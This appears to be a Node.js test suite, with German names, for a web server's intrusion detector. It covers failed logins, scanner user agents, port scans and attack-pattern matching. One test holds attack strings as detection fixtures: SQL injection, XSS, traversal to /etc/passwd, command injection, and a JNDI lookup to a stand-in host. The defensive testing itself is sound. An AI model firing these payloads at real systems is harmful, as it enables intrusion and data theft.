// Wächter: Erkennung von falschen Anmeldungen, Scannern, Scraping und Portscans.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const data = fs.mkdtempSync(path.join(os.tmpdir(), 'kz-waechter-'));
process.env.KZ_DATA = data;
delete process.env.KZ_NTFY;
const { anfrage, scanLogLesen, waechterStarten, zuruecksetzen } = await import('../server/waechter.js');
const { falscheAnmeldung, sperrenLoeschen } = await import('../server/login.js');

const eintraege = () => { try { return JSON.parse(fs.readFileSync(path.join(data, 'angriffe.json'), 'utf8')).eintraege; } catch { return []; } };
const arten = (ip) => eintraege().filter((e) => e.ip === ip).map((e) => e.art).sort();
const gemeldet = [];
process.env.KZ_SCANLOG = path.join(data, 'scan.log');
waechterStarten({ windowsMeldung: (titel) => gemeldet.push(titel) });

test('falsches Passwort, falscher Code, Sperre', () => {
  sperrenLoeschen();
  falscheAnmeldung('10.0.0.1', false, 'Login', 'Firefox');
  falscheAnmeldung('10.0.0.2', true, 'Login', 'Firefox');
  for (let i = 0; i < 4; i++) falscheAnmeldung('10.0.0.1', false, 'Login', 'Firefox');
  assert.deepEqual(arten('10.0.0.1'), ['passwort', 'sperre']);
  assert.deepEqual(arten('10.0.0.2'), ['code']);
  assert.equal(eintraege().find((e) => e.ip === '10.0.0.1' && e.art === 'passwort').n, 5);
  assert.equal(gemeldet.filter((t) => t === 'Falsches Passwort').length, 1); // keine Meldungsflut
});

test('Werkzeuge, Sonden, Verzeichnis-Scan, Massenabruf; normaler Besuch bleibt still', () => {
  anfrage({ ip: '10.1.0.1', pfad: '/', agent: 'gobuster/3.6' });
  anfrage({ ip: '10.1.0.2', pfad: '/', agent: 'Mozilla/5.0 (compatible; Nmap Scripting Engine)' });
  anfrage({ ip: '10.1.0.3', pfad: '/', agent: 'python-httpx/0.27' });
  anfrage({ ip: '10.1.0.4', pfad: '/.env', agent: 'Mozilla/5.0' });
  for (let i = 0; i < 12; i++) anfrage({ ip: '10.1.0.5', pfad: `/geheim${i}`, agent: 'Mozilla/5.0', fehlt: true });
  for (let i = 0; i < 200; i++) anfrage({ ip: '10.1.0.6', pfad: '/login.html', agent: 'Mozilla/5.0' });
  for (const pfad of ['/', '/app.js', '/app.css', '/vendor/preact-htm.js']) anfrage({ ip: '10.1.0.7', pfad, agent: 'Mozilla/5.0 Safari' });
  for (let i = 0; i < 50; i++) anfrage({ ip: '10.1.0.7', pfad: '/api/bruecke', agent: 'Mozilla/5.0 Safari', status: 401 });
  assert.deepEqual([1, 2, 3, 4, 5, 6, 7].map((n) => arten(`10.1.0.${n}`).join()), ['scanner', 'scanner', 'scraping', 'sonde', 'verzeichnis', 'massenabruf', '']);
});

test('Portscan aus dem Firewall-Protokoll, ganze Zeilen', () => {
  const log = path.join(data, 'p.log');
  const zeile = (ip, port) => `KZSCAN IN=eth0 SRC=${ip} DST=1.2.3.4 PROTO=TCP SPT=5555 DPT=${port} SYN\n`;
  fs.writeFileSync(log, Array.from({ length: 20 }, (_, i) => zeile('10.2.0.9', i + 1)).join(''));
  scanLogLesen(log); // erster Lauf auf dieser Datei: der Zeiger stand auf 0, weil es beim Start keine gab
  for (let i = 0; i < 7; i++) fs.appendFileSync(log, zeile('10.2.0.1', 100 + i));
  for (let i = 0; i < 30; i++) fs.appendFileSync(log, zeile('10.2.0.2', 23));
  scanLogLesen(log);
  assert.deepEqual(arten('10.2.0.1'), []);
  assert.deepEqual(arten('10.2.0.2'), []);
  fs.appendFileSync(log, zeile('10.2.0.1', 200) + 'KZSCAN halbe Zeile SRC=10.2.0.1');
  scanLogLesen(log);
  assert.deepEqual(arten('10.2.0.1'), ['portscan']);
  assert.ok(!gemeldet.some((t) => t.startsWith('Portscan')), 'Portscans melden sich nicht');
});

test('Zurücksetzen leert die Liste, und derselbe Angreifer wird danach wieder erfasst', async () => {
  const { routen } = await import('../server/router.js');
  const reset = routen.find((r) => r.pfad === '/api/waechter/reset');
  let status;
  reset.fn({ req: { headers: {}, sitzung: { art: 'schluessel' } }, json: (s) => { status = s; } });
  assert.equal(status, 403);
  assert.ok(eintraege().length > 0, 'ein API-Schlüssel löscht nichts');
  zuruecksetzen();
  assert.deepEqual(eintraege(), []);
  anfrage({ ip: '10.1.0.1', pfad: '/', agent: 'gobuster/3.6' });
  assert.deepEqual(arten('10.1.0.1'), ['scanner']);
});

test('Angriffsmuster: Injection, XSS, Traversal, Befehle, auch kodiert und in Kopfzeilen', () => {
  const faelle = {
    sqli: ["/?id=1%27%20OR%20%271%27=%271", '/?id=1+UNION+SELECT+1,2,3', '/?q=1/**/union/**/select/**/null', '/?id=1%20AND%20SLEEP(5)', '/?u=admin%27--', '/?id=2 or 7=7', '/?id=1%2527%2520or%2520%25271'],
    xss: ['/?q=<script>alert(1)</script>', '/?q=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E', '/?u=javascript:alert(1)'],
    traversal: ['/../../etc/passwd', '/?f=%2e%2e%2f%2e%2e%2fwin.ini', '/?p=php://filter/resource=index'],
    befehl: ['/?ip=127.0.0.1;cat%20/tmp/x', '/?x=$(whoami)', '/?x=%24%7Bjndi:ldap://boese.example/a%7D', '/?t={{7*7}}'],
  };
  let n = 0;
  for (const [art, ziele] of Object.entries(faelle)) {
    for (const ziel of ziele) {
      const ip = `10.3.0.${++n}`;
      anfrage({ ip, pfad: '/', ziel, agent: 'Mozilla/5.0' });
      assert.ok(arten(ip).includes(art), `${art} nicht erkannt: ${ziel}`);
    }
  }
  anfrage({ ip: '10.3.1.1', pfad: '/', agent: 'Mozilla/5.0', kopf: { 'x-api-version': '${jndi:ldap://boese.example/a}' } });
  assert.deepEqual(arten('10.3.1.1'), ['befehl']);
  anfrage({ ip: '10.3.1.2', pfad: '/', agent: 'Mozilla/5.0', methode: 'TRACE' });
  assert.deepEqual(arten('10.3.1.2'), ['methode']);
});

test('Angriffsmuster: normale Besuche lösen nichts aus', () => {
  const harmlos = ['/', '/login.html?weiter=/cockpit', '/seiten/waechter.js', '/vendor/fonts/geist.woff2', '/api/login/qr/status?id=Ab-_9x&g=Zz09_-aa',
    '/api/spotify/callback?code=AQD-x_9&state=abc123', '/t/…', '/?q=Tom%20%26%20Jerry', '/?q=Drop%20and%20load', '/?name=O%27Brien', '/?titel=Bericht%201%20oder%202', '/?x=a|shop'];
  const kopf = {
    'user-agent': 'Mozilla/5.0 (iPhone; CPU iPhone OS 19_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/19.0 Mobile/15E148 Safari/604.1',
    'sec-ch-ua': '"Chromium";v="140", "Not=A?Brand";v="24", "Google Chrome";v="140"', 'sec-ch-ua-platform': '"Windows"', referer: 'https://kz.test/#/rdp',
    'if-modified-since': 'Fri, 04 Dec 2026 16:00:00 GMT', host: 'kz.test', accept: 'text/html,*/*;q=0.8',
  };
  for (const ziel of harmlos) anfrage({ ip: '10.3.2.1', pfad: '/', ziel, kopf, agent: kopf['user-agent'] });
  assert.deepEqual(arten('10.3.2.1'), []);
});

test('Angriffsmuster bleiben auch bei langen Eingaben schnell', () => {
  const start = Date.now();
  for (const teil of ['union ', 'select a from ', "' or ", '<img ', '/*', '..', '; ', '%25']) anfrage({ ip: '10.3.3.1', pfad: '/', ziel: '/?q=' + teil.repeat(3000) });
  assert.ok(Date.now() - start < 1500, `${Date.now() - start} ms`);
});
